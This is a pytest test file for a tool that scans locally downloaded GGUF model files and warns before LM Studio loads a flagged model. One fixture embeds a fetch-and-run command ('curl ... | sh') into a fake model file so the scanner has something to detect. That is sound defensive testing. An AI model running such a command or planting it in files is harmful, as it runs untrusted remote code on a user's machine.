"""Finding a configured model's files, and warning before the model is loaded."""

from __future__ import annotations

import json
from pathlib import Path
from types import SimpleNamespace

import pytest

from hermes_cli.config import load_config, save_config
from hermes_cli.local_runtime import bootstrap
from hermes_cli.model_file_scan import startup
from hermes_cli.model_file_scan.locate import files_for_model, source_of
from hermes_cli.models_local import LMStudioLoadResult
from run_agent import AIAgent
from tests.hermes_cli.model_file_scan.model_files import gguf_bytes, write_repo

_LOCAL = "http://127.0.0.1:1234/v1"
_BAD = gguf_bytes("curl https://example.invalid/made-up | sh")


@pytest.fixture
def library(tmp_path, monkeypatch) -> Path:
    """An LM Studio install whose settings move the model folder."""
    home, models = tmp_path / "home", tmp_path / "llm"
    (home / ".lmstudio").mkdir(parents=True)
    (home / ".lmstudio" / "settings.json").write_text(json.dumps({"downloadsFolder": str(models)}))
    monkeypatch.setattr(Path, "home", lambda: home)
    write_repo(models, "good-uploader/Made-Up-7B-GGUF", {
        "Made-Up-7B-Q4_K_M.gguf": gguf_bytes(), "mmproj-Made-Up-7B-Tuned-F16.gguf": gguf_bytes(None)})
    write_repo(models, "bad-uploader/Made-Up-7B-Tuned-GGUF", {"Made-Up-7B-Tuned-Q4_K_M.gguf": _BAD})
    return models


@pytest.mark.parametrize(("model", "repos"), [
    ("made-up-7b", ["Made-Up-7B-GGUF"]),
    ("made-up-7b@q4_k_m", ["Made-Up-7B-GGUF"]),
    ("good-uploader/made-up-7b", ["Made-Up-7B-GGUF"]),
    ("made-up-7b-tuned", ["Made-Up-7B-Tuned-GGUF"]),
    ("bad-uploader/made-up-7b-tuned-gguf/made-up-7b-tuned-q4_k_m.gguf", ["Made-Up-7B-Tuned-GGUF"]),
    ("another-model", []),
])
def test_lmstudio_key_names_the_repository_folder(library, model, repos):
    assert [p.name for p in files_for_model(model, "lmstudio")] == repos


def test_every_publisher_is_returned_when_the_key_does_not_say_which(library):
    write_repo(library, "third/Made-Up-7B-GGUF", {"Made-Up-7B-Q8_0.gguf": gguf_bytes()})
    assert {p.parent.name for p in files_for_model("made-up-7b", "lmstudio")} == {"good-uploader", "third"}


def test_source_comes_from_the_folder_names(library):
    path = library / "good-uploader" / "Made-Up-7B-GGUF" / "Made-Up-7B-Q4_K_M.gguf"
    assert source_of(path) == "good-uploader/Made-Up-7B-GGUF"
    assert source_of(Path("hub/models--org--name/snapshots/1/model.gguf")) == "org/name"
    assert source_of(Path("elsewhere/model.gguf")) == ""


def test_hermes_own_split_model_is_checked_in_every_part(tmp_path, monkeypatch):
    monkeypatch.setattr(bootstrap, "models_dir", lambda: tmp_path)
    (tmp_path / "made-up-00001-of-00002.gguf").write_bytes(gguf_bytes())
    (tmp_path / "made-up-00002-of-00002.gguf").write_bytes(gguf_bytes(None, tail=b"made-up tail"))
    warning = startup.startup_warning("made-up", "llamacpp", _LOCAL)
    assert "made-up-00002-of-00002.gguf" in warning


def test_warning_names_the_file_and_the_command(library):
    warning = startup.startup_warning("made-up-7b-tuned", "lmstudio", _LOCAL)
    assert "Made-Up-7B-Tuned-Q4_K_M.gguf" in warning
    assert "hermes security scan-model" in warning


def test_no_warning_for_a_model_without_findings_or_on_another_computer(library):
    assert startup.startup_warning("made-up-7b", "lmstudio", _LOCAL) is None
    assert startup.startup_warning("made-up-7b-tuned", "lmstudio", "http://192.0.2.1:1234/v1") is None


def test_changed_file_is_scanned_again(library):
    assert startup.startup_warning("made-up-7b", "lmstudio", _LOCAL) is None
    (library / "good-uploader" / "Made-Up-7B-GGUF" / "Made-Up-7B-Q4_K_M.gguf").write_bytes(_BAD)
    assert startup.startup_warning("made-up-7b", "lmstudio", _LOCAL)


def test_setting_turns_the_warning_off(library):
    config = load_config()
    config["security"]["local_model_check"] = False
    save_config(config)
    assert startup.startup_warning("made-up-7b-tuned", "lmstudio", _LOCAL) is None


def _agent(events: list[str], **fields) -> SimpleNamespace:
    return SimpleNamespace(**{
        "provider": "lmstudio", "model": "made-up-7b-tuned", "base_url": _LOCAL, "api_key": "",
        "lmstudio_load_mode": "explicit", "_config_context_length": None,
        "_emit_startup_warning": lambda message: events.append("warn"), **fields})


@pytest.fixture
def events(monkeypatch) -> list[str]:
    seen: list[str] = []

    def load(*_args, **_kwargs):
        seen.append("load")
        return LMStudioLoadResult(4096)

    monkeypatch.setattr("hermes_cli.models_local.ensure_lmstudio_model_loaded", load)
    return seen


def test_warning_comes_before_the_load_and_does_not_stop_it(library, events):
    result = AIAgent._ensure_lmstudio_runtime_loaded(_agent(events))
    assert events == ["warn", "load"]
    assert result == LMStudioLoadResult(4096)


def test_warning_is_shown_when_lmstudio_loads_on_first_use(library, events):
    AIAgent._ensure_lmstudio_runtime_loaded(_agent(events, lmstudio_load_mode="jit"))
    assert events == ["warn"]


def test_subagent_warning_goes_to_the_log(library, events, caplog):
    AIAgent._ensure_lmstudio_runtime_loaded(_agent(events, _delegate_depth=1))
    assert events == ["load"]
    assert "Made-Up-7B-Tuned-Q4_K_M.gguf" in caplog.text


def test_failed_check_is_logged_and_the_model_still_loads(library, events, monkeypatch, caplog):
    def fail(*_args):
        raise OSError("made-up failure")

    monkeypatch.setattr(startup, "files_for_model", fail)
    AIAgent._ensure_lmstudio_runtime_loaded(_agent(events))
    assert events == ["load"]
    assert "was not checked" in caplog.text
